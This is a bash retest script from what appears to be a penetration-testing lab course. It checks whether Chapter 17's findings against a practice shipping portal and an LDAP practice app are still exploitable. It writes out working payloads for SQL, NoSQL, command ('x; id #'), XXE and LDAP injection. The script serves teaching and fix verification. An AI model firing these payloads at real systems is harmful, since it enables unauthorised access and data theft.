#!/bin/bash
# retest.sh: tries the attack behind each of Chapter 17's findings
# again, and the LDAP practice app's, and says whether it still works.
# Run it from corvane-lab/lab on your computer:
#   ../scripts/ch17/retest.sh
# It changes nothing in the portal. LAB ONLY.
K() { docker exec -w /root/ch17 kali bash -c "$1"; }
P=https://portal.corvane.example
report() {  # report ID "what" OPEN|FIXED "evidence"
  printf '%-4s %-36s %-6s %s\n' "$1" "$2" "$3" "$4"; }
K "curl -s -o /dev/null -c ben.jar --json @ben.json $P/api/login"

# F32a: the search box, through the backslash
r=$(K "./union.sh 'SELECT @@version, 2, 3, 4, 5, 6, UTC_TIMESTAMP()' \
  2>/dev/null | cut -f1")
case "$r" in *MariaDB*) s=OPEN ;; *) s=FIXED ;; esac
report F32a "SQL injection in search (q)" $s "${r:-no rows}"

# F32b: the sort column, true and false conditions
order() { K "curl -s -b ben.jar -G $P/api/shipments --data-urlencode \
  \"sort=(CASE WHEN $1 THEN ref ELSE status END)\" --data-urlencode \
  dir=asc | jq -r '[.shipments[]?.ref] | join(\",\")' 2>/dev/null"; }
a=$(order "1=1"); b=$(order "1=2")
[ -n "$a" ] && [ "$a" != "$b" ] && s=OPEN || s=FIXED
r=$(K "curl -s -o /dev/null -w '%{http_code}' -b ben.jar -G \
  $P/api/shipments --data-urlencode 'sort=(CASE WHEN 1=1 THEN ref END)'")
report F32b "SQL injection in sort" $s "$r"

# F33: the tracking page, postcode {"$ne": null}
r=$(K "curl -s -o /dev/null -w '%{http_code}' --json \
  '{\"ref\": \"CVN-2612-06347\", \"postcode\": {\"\$ne\": null}}' \
  $P/api/track")
[ "$r" = 200 ] && s=OPEN || s=FIXED
report F33 "NoSQL injection in tracking" $s "$r"

# F34: the carrier check, as the support test account
K "./oidc-signin.py support.json > /dev/null"
r=$(K "./check.sh 'x; id #'" | grep -o 'uid=[0-9]*([a-z]*)' )
[ -n "$r" ] && s=OPEN || s=FIXED
report F34 "command injection in carrier check" $s "${r:-no uid}"

# F35: the booking upload, an external entity
r=$(K "curl -s -b ben.jar -H 'Content-Type: application/xml' \
  --data-binary @booking-xxe.xml $P/api/bookings/upload |
  jq -r '.bookings[0].consignee // .error' | head -1")
case "$r" in portal-app*) s=OPEN ;; *) s=FIXED ;; esac
report F35 "XXE in booking upload" $s "${r:-(empty)}"

# L1: the LDAP practice app, PIN "*"
r=$(K "curl -s -o /dev/null -w '%{http_code}' --json \
  '{\"driver\": \"pentest-driver\", \"pin\": \"*\"}' \
  http://dispatch.lab.test/checkin")
[ "$r" = 200 ] && s=OPEN || s=FIXED
report L1 "LDAP injection in practice app" $s "$r"
